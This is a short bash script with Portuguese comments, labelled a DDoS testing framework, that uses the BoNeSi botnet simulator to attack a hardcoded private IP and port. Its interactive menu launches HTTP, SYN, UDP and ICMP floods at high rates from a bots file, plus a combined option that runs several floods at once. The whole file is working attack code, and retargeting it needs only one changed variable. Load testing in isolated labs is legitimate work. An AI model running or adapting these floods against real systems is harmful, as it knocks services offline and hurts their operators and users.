#!/bin/bash

# Script de ataque usando BoNeSi
# Criado por: https://github.com/TaylorReis-lab

TARGET_IP="172.20.0.10"
TARGET_PORT="80"
BOTS_FILE="/opt/bonesi/bots.txt"

echo "=========================================="
echo "  BoNeSi DDoS Testing Framework"
echo "  Criador: https://github.com/TaylorReis-lab"
echo "=========================================="
echo ""
echo "Alvo: $TARGET_IP:$TARGET_PORT"
echo "Arquivo de Bots: $BOTS_FILE"
echo ""

# Função para ataque HTTP Flood
http_flood() {
    echo "[*] Iniciando HTTP Flood..."
    /opt/bonesi/bonesi -i $BOTS_FILE $TARGET_IP:$TARGET_PORT -p http -r 1000 -t 60
}

# Função para ataque TCP SYN Flood
syn_flood() {
    echo "[*] Iniciando SYN Flood..."
    /opt/bonesi/bonesi -i $BOTS_FILE $TARGET_IP:$TARGET_PORT -p tcp -r 2000 -t 60
}

# Função para ataque UDP Flood
udp_flood() {
    echo "[*] Iniciando UDP Flood..."
    /opt/bonesi/bonesi -i $BOTS_FILE $TARGET_IP:$TARGET_PORT -p udp -r 1500 -t 60
}

# Função para ataque ICMP Flood
icmp_flood() {
    echo "[*] Iniciando ICMP Flood..."
    /opt/bonesi/bonesi -i $BOTS_FILE $TARGET_IP -p icmp -r 1000 -t 60
}

# Menu interativo
show_menu() {
    echo ""
    echo "Selecione o tipo de ataque:"
    echo "1) HTTP Flood"
    echo "2) SYN Flood"
    echo "3) UDP Flood"
    echo "4) ICMP Flood"
    echo "5) Ataque Combinado (todos)"
    echo "6) Sair"
    echo ""
    read -p "Opção: " choice

    case $choice in
        1) http_flood ;;
        2) syn_flood ;;
        3) udp_flood ;;
        4) icmp_flood ;;
        5) 
            echo "[*] Executando ataque combinado..."
            http_flood &
            sleep 5
            syn_flood &
            sleep 5
            udp_flood &
            wait
            ;;
        6) exit 0 ;;
        *) echo "Opção inválida!" ;;
    esac
}

# Loop do menu
while true; do
    show_menu
done
